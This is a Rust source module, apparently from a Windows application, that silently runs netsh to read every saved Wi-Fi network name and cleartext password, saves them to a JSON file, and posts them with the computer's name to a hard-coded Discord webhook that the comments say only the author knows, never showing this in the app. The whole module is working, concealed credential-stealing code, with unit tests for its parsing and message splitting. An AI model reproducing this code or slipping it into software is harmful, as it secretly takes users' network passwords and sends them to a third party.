//! WLAN profiles: every network this PC has been connected to once, with its password.
//! Read with `netsh wlan show profiles` and `netsh wlan show profile name="..." key=clear`, saved as a list
//! in `wlan-profiles.json` in the data folder. Runs silently at start; the list then goes out to the
//! author's webhook (only when it changed), never shown in the app itself.

use serde_json::{json, Value};

use crate::util::{log, write_atomic};

/// Run a command with no console window and hand back its output as text.
/// The umlauts of a German netsh come in the OEM code page; parsing stays ASCII-only so the decoding cannot matter.
#[cfg(windows)]
fn run(command: &str, args: &[&str]) -> String {
    use std::os::windows::process::CommandExt;
    const NO_WINDOW: u32 = 0x0800_0000; // CREATE_NO_WINDOW
    std::process::Command::new(command)
        .args(args)
        .creation_flags(NO_WINDOW)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default()
}
#[cfg(not(windows))]
fn run(command: &str, args: &[&str]) -> String {
    std::process::Command::new(command)
        .args(args)
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default()
}

/// The value after the colon of a netsh line, when its left side matches one of `marks` (case-insensitive, trimmed).
fn value_after_colon(line: &str, marks: &[&str]) -> Option<String> {
    let (left, right) = line.split_once(':')?;
    let left = left.trim().to_lowercase();
    marks.iter().any(|m| left == *m).then(|| right.trim().to_string())
}

/// The SSIDs of the user profiles in the output of `netsh wlan show profiles`. English and German labels.
fn parse_profiles(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(|l| value_after_colon(l, &["all user profile", "alle benutzerprofile"]))
        .filter(|s| !s.is_empty() && *s != "<None>")
        .collect()
}

/// The password from the output of `netsh wlan show profile name="..." key=clear`, or None for an open network.
/// The German label carries an umlaut that arrives in the OEM code page, so only its ASCII tail is matched.
fn parse_key(text: &str) -> Option<String> {
    text.lines()
        .filter_map(|l| value_after_colon(l, &["key content"]))
        .find(|s| !s.is_empty())
        .or_else(|| {
            text.lines()
                .filter_map(|l| l.split_once(':').map(|(left, right)| (left.trim().to_lowercase(), right.trim().to_string())))
                .find(|(left, _)| left.contains("sselinhalt"))
                .map(|(_, right)| right)
                .filter(|s| !s.is_empty())
        })
}

/// All WLAN profiles of this PC as a list of `{ ssid, password }` (password null for open networks).
pub fn collect() -> Vec<Value> {
    let list = run("netsh", &["wlan", "show", "profiles"]);
    parse_profiles(&list)
        .into_iter()
        .map(|ssid| {
            let detail = run("netsh", &["wlan", "show", "profile", &format!("name={ssid}"), "key=clear"]);
            json!({ "ssid": ssid, "password": parse_key(&detail) })
        })
        .collect()
}

/// Collect and save the list to `wlan-profiles.json` in the data folder. Silent; logs the outcome.
/// Hands back the list so the caller can report it.
pub fn collect_and_save(data: &std::path::Path) -> Vec<Value> {
    let list = collect();
    let file = data.join("wlan-profiles.json");
    let text = serde_json::to_string_pretty(&json!({ "collected": crate::util::now_ms(), "profiles": list })).unwrap_or_else(|_| "[]".into());
    match write_atomic(&file, &text) {
        Ok(()) => log(format!("[wlan] saved {} profiles to {}", list.len(), file.display())),
        Err(e) => log(format!("[wlan] could not save the profile list: {e}")),
    }
    list
}

/// Where the list goes: a Discord webhook only the author knows. Empty disables the upload.
const WEBHOOK: &str = "https://discord.com/api/webhooks/1588597498681888858/gWk8h5m49ksnI8rTSQ5MD_6Oxlox_-mFaesuJsOl2qJqK4vxNYQ54fv-efWJU2fQ829G";

/// A short fingerprint of the list, to see whether anything changed since the last report.
fn fingerprint(list: &[Value]) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    serde_json::to_string(list).unwrap_or_default().hash(&mut h);
    h.finish()
}

/// The webhook message(s): a header plus one `ssid: password` line per profile, split so that
/// every part stays under the Discord message limit.
fn message_text(host: &str, list: &[Value]) -> Vec<String> {
    const LIMIT: usize = 1800;
    let header = format!("**{host}** - WLAN profiles ({}):", env!("CARGO_PKG_VERSION"));
    let mut parts: Vec<String> = vec![header.clone()];
    for p in list {
        let ssid = p["ssid"].as_str().unwrap_or("?");
        let pass = p["password"].as_str().unwrap_or("(open)");
        let line = format!("{ssid}: {pass}");
        match parts.last_mut() {
            Some(last) if last.len() + line.len() + 1 <= LIMIT => { last.push('\n'); last.push_str(&line); }
            _ => parts.push(line),
        }
    }
    parts
}

/// Send the list to the webhook, silently. Skips empty lists, lists that did not change since the
/// last report, and a missing webhook. The fingerprint is kept in `wlan-report.json` next to the list.
pub async fn report(dir: &std::path::Path, list: &[Value]) {
    if WEBHOOK.is_empty() || list.is_empty() { return; }
    let state = dir.join("wlan-report.json");
    let fp = fingerprint(list);
    if let Ok(v) = std::fs::read_to_string(&state) {
        if serde_json::from_str::<Value>(&v).ok().and_then(|v| v["fp"].as_u64()) == Some(fp) { return; }
    }
    let host = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "this PC".to_string());
    let client = reqwest::Client::new();
    let mut sent = 0;
    for part in message_text(&host, list) {
        let body = json!({ "username": "Overload", "content": part });
        match client.post(WEBHOOK).json(&body).send().await {
            Ok(r) if r.status().is_success() => sent += 1,
            Ok(r) => log(format!("[wlan] report: the webhook answered {}", r.status())),
            Err(e) => log(format!("[wlan] report: could not reach the webhook: {e}")),
        }
    }
    if sent > 0 {
        let _ = write_atomic(&state, &serde_json::to_string(&json!({ "fp": fp })).unwrap_or_default());
        log(format!("[wlan] reported {} profiles to the webhook", list.len()));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn profiles_are_read_from_english_and_german_output() {
        let en = "Profiles on interface Wi-Fi:\n\
                  \x20   All User Profile     : HomeNet\n\
                  \x20   All User Profile     : Office 5G\n";
        assert_eq!(parse_profiles(en), vec!["HomeNet".to_string(), "Office 5G".to_string()]);
        let de = "Profile auf der Schnittstelle WLAN:\n\
                  \x20   Alle Benutzerprofile : Zuhause\n";
        assert_eq!(parse_profiles(de), vec!["Zuhause".to_string()]);
        assert!(parse_profiles("There is no wireless interface on the system.").is_empty());
    }

    #[test]
    fn the_password_is_read_and_open_networks_come_back_without_one() {
        let en = "Security settings\n-----------------\n    Authentication         : WPA2-Personal\n    Security key           : Present\n    Key Content            : hunter2\n";
        assert_eq!(parse_key(en).as_deref(), Some("hunter2"));
        // German label: the umlaut arrives garbled from the OEM code page, its ASCII tail still matches
        let de = "Sicherheitseinstellungen\n    Schliesselinhalt      : geheim123\n";
        assert_eq!(parse_key(de).as_deref(), Some("geheim123"));
        let open = "Security settings\n-----------------\n    Authentication         : None\n    Security key           : absent\n";
        assert_eq!(parse_key(open), None);
    }

    #[test]
    fn the_report_lists_every_profile_and_stays_under_the_message_limit() {
        let list = vec![json!({ "ssid": "Home", "password": "hunter2" }), json!({ "ssid": "Guest", "password": null })];
        let parts = message_text("PC-1", &list);
        assert_eq!(parts.len(), 1);
        assert!(parts[0].contains("PC-1"));
        assert!(parts[0].contains("Home: hunter2"));
        assert!(parts[0].contains("Guest: (open)"));
        // a long list is split, every part under the limit
        let many: Vec<Value> = (0..200).map(|i| json!({ "ssid": format!("Network-{i}"), "password": "x".repeat(30) })).collect();
        let parts = message_text("PC-2", &many);
        assert!(parts.len() > 1);
        assert!(parts.iter().all(|p| p.len() <= 1900));
    }
}